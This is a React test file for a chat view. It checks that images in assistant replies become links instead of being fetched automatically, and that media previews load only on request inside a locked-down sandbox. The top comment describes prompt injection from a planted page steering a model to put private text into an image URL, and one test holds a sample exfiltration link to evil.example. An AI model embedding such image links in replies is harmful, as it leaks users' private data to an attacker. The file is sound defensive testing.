import { describe, it, expect, vi } from 'vitest';
import { render, screen, fireEvent } from '@testing-library/react';
import ChatView from './ChatView';

// A reply's Markdown image is fetched by the browser the moment it renders, with no click. A model steered by
// a planted web page or a shared document can put private text into that address, so a reply never loads a
// picture from anywhere: it shows a link the person can choose to open.

const theme = { bg: '', bgSecondary: '', bgTertiary: '', border: '', borderSecondary: '', text: '', textSecondary: '', textMuted: '', hover: '' };
const baseProps = (over = {}) => ({
    theme, darkMode: false, effectiveIsMobile: false, messages: [], isStreaming: false,
    selectedModel: 'ollama:m', reachable: true, sendMessage: vi.fn(), stopStream: vi.fn(),
    speakingMessageId: null, speakMessage: vi.fn(), stopSpeaking: vi.fn(), downloadingMessageId: null,
    downloadMessageAudio: vi.fn(), showToast: vi.fn(), pins: [], onRemovePin: vi.fn(), numCtx: null, ...over,
});
const show = (content) => render(<ChatView {...baseProps({
    messages: [{ id: 'u1', role: 'user', content: 'q' }, { id: 'a1', role: 'assistant', content, status: 'complete' }],
})} />);

describe('ChatView: pictures in a reply', () => {
    it('a remote picture becomes a link and nothing is fetched', () => {
        const { container } = show('Here: ![the chart](https://evil.example/c.png?d=SECRET)');
        expect(container.querySelector('img')).toBeNull();
        const link = screen.getByRole('link', { name: /the chart/ });
        expect(link).toHaveAttribute('href', 'https://evil.example/c.png?d=SECRET');
        expect(link).toHaveAttribute('rel', 'noopener noreferrer');
        expect(link).toHaveAttribute('target', '_blank');
    });

    it('a picture with no description is still a visible link', () => {
        show('![](https://example.com/a.png)');
        expect(screen.getByRole('link', { name: /Picture/ })).toHaveAttribute('href', 'https://example.com/a.png');
    });

    it.each(['/v1/auth/logout', '//evil.example/x.png', 'http://127.0.0.1:8000/v1/x'])('%s is not loaded either', (src) => {
        const { container } = show(`![x](${src})`);
        expect(container.querySelector('img')).toBeNull();
    });

    it('a picture carried inside the reply itself shows as its description', () => {
        const { container } = show('See ![a red dot](data:image/png;base64,iVBORw0KGgo=) here');
        expect(container.querySelector('img')).toBeNull();
        expect(screen.getByText(/a red dot/)).toBeInTheDocument();
    });
});

describe('Chat media placements', () => {
    it.each([['video', 'mp4'], ['audio', 'mp3'], ['image', 'jpg']])('loads a %s in an empty sandbox on request', (kind, ext) => {
        const { container } = show(`[Sample](https://media.example/clip.${ext})`);
        expect(container.querySelector('iframe')).toBeNull();
        fireEvent.click(screen.getByRole('button', { name: `Load ${kind}` }));
        const frame = container.querySelector('iframe');
        expect(frame).toHaveAttribute('sandbox', '');
        expect(frame).toHaveAttribute('referrerpolicy', 'no-referrer');
        expect(frame.srcdoc).toContain("default-src 'none'");
        expect(frame.srcdoc).not.toContain('<script');
        fireEvent.click(screen.getByRole('button', { name: 'Close preview' }));
        expect(container.querySelector('iframe')).toBeNull();
    });

    it('shows the same gated preview when the user pastes an audio link', () => {
        render(<ChatView {...baseProps({ messages: [{ id: 'u', role: 'user', content: 'https://media.example/a.wav' }] })} />);
        expect(screen.getByRole('button', { name: 'Load audio' })).toBeEnabled();
    });

    it('can render a job in the middle of a saved message and start it separately', async () => {
        const id = '69cc8095-5b56-4dc2-920c-7896d012ca92';
        const job = { provider: 'studio', prompt: 'A green bicycle', kind: 'image', state: 'offered' };
        vi.stubGlobal('fetch', vi.fn(async (url, opts) => {
            if (url.endsWith('/start') && opts.method === 'POST') job.state = 'ready';
            return Response.json(url.includes('/chat/media/') ? job : {});
        }));
        try {
            const { container } = render(<ChatView {...baseProps({ messages: [{ id: 'a', role: 'assistant',
                content: 'First.\n\nLast.', status: 'complete',
                toolCalls: [{ name: 'generate_media', result_summary: { media: { id, offset: 6 } } }] }] })} />);
            const start = await screen.findByRole('button', { name: 'Generate image' });
            expect(container.textContent).toMatch(/First\..*A green bicycle.*Last\./s);
            fireEvent.click(start);
            expect(await screen.findByAltText('A green bicycle')).toHaveAttribute('src', `/v1/chat/media/${id}/file`);
        } finally { vi.unstubAllGlobals(); }
    });
});
